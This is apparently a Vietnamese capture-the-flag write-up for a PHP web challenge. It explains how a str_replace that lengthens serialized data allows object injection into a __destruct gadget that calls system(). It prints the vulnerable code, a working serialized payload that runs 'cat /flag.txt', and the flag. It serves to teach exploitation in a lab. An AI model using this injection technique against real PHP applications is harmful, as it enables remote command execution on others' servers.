# Slopped_Wishing_Well


| Competition | WannaGame Freshman 2026 |
|---|---|
| Category | Web |
| Author | `ahrial, hacked by devobass` |


---


## Solution
Lướt sơ qua thì bài này code ngắn chỉ cần tập trung vào php.

```php
class SixSeven {
    public $data = null;

    public function __construct($data = null) {
        $this->data = $data;
    }

    public function __destruct() {
        if (
            is_array($this->data) &&
            isset($this->data['params'], $this->data['command']) &&
            $this->data['params'] === 'loveiswar'
        ) {
            system($this->data['command']);
        }
    }
}
```

Phần function `_destruct` kiểm tra xem `$this->data` có phải là một mảng hay không, đồng thời kiểm tra sự tồn tại của hai key `params` và `command`.
Nếu đáp ứng được các điều kiện trên chương trình sẽ thực thi lệnh được lưu trữ trong `$this->data['command']` thông qua hàm `system`.
```php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $name = (string) ($_POST['name'] ?? '');
    $wish = (string) ($_POST['wish'] ?? '');

    if (strpos($name . $wish, 'S:') !== false) {
        $error = 'Unsupported serialization format.';
    } else {
        $wishData = serialize(new Wish($name, $wish));

        # I dont like devobass
        $wishData = str_replace('devobass', 'idontlikethis', $wishData);

        try {
            $output = unserialize($wishData);
        } catch (Throwable $exception) {
            $error = $exception->getMessage();
        }

        if ($output === false) {
            $error = 'Who are you? :(';
        }
    }
}
```

Ở đây input nhập vào được ép kiểu `string` sau đó được dùng để `serialize` object Wish và lưu vào `$wishData`.

Tiếp theo hệ thống chạy lệnh này:
```php
$wishData = str_replace('devobass', 'idontlikethis', $wishData);
```
Hàm `str_replace` tìm và thay các giá trị `devobass` bằng `idontlikethis` rồi lưu vào `$wishData`.

Vấn đề nằm ở đây, `devobass` có độ dài 8 ký tự, trong khi `idontlikethis` có độ dài 13 ký tự, tạo ra sự chênh lệch 5 ký tự. Điều này khiến độ dài được ghi trong serialized string không còn khớp với dữ liệu thực tế, khi đó `unserialize()` trả về giá trị false.

Vậy nên nếu ta tận dụng được sự chênh lệch đó và thay vào bằng payload có độ dài đúng bằng số kí tục chênh lệch thì chương thì sẽ không trả về false.

Ta có thể chèn đoạn serialized payload 115 ký tự này vào `$name`:

```php
";s:4:"wish";O:8:"SixSeven":1:{s:4:"data";a:2:{s:6:"params";s:9:"loveiswar";s:7:"command";s:13:"cat /flag.txt";}}} 
```

Chênh lệch mỗi lần xuất hiện `devobass` là 5 vậy ta cần 23 lần như vậy.

```
devobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobassdevobass";s:4:"wish";O:8:"SixSeven":1:{s:4:"data";a:2:{s:6:"params";s:9:"loveiswar";s:7:"command";s:13:"cat /flag.txt";}}} 
```

Flag: W1{hacked_by_devobass_ahrial_bi_lo_flag_sieu_oc_cho}
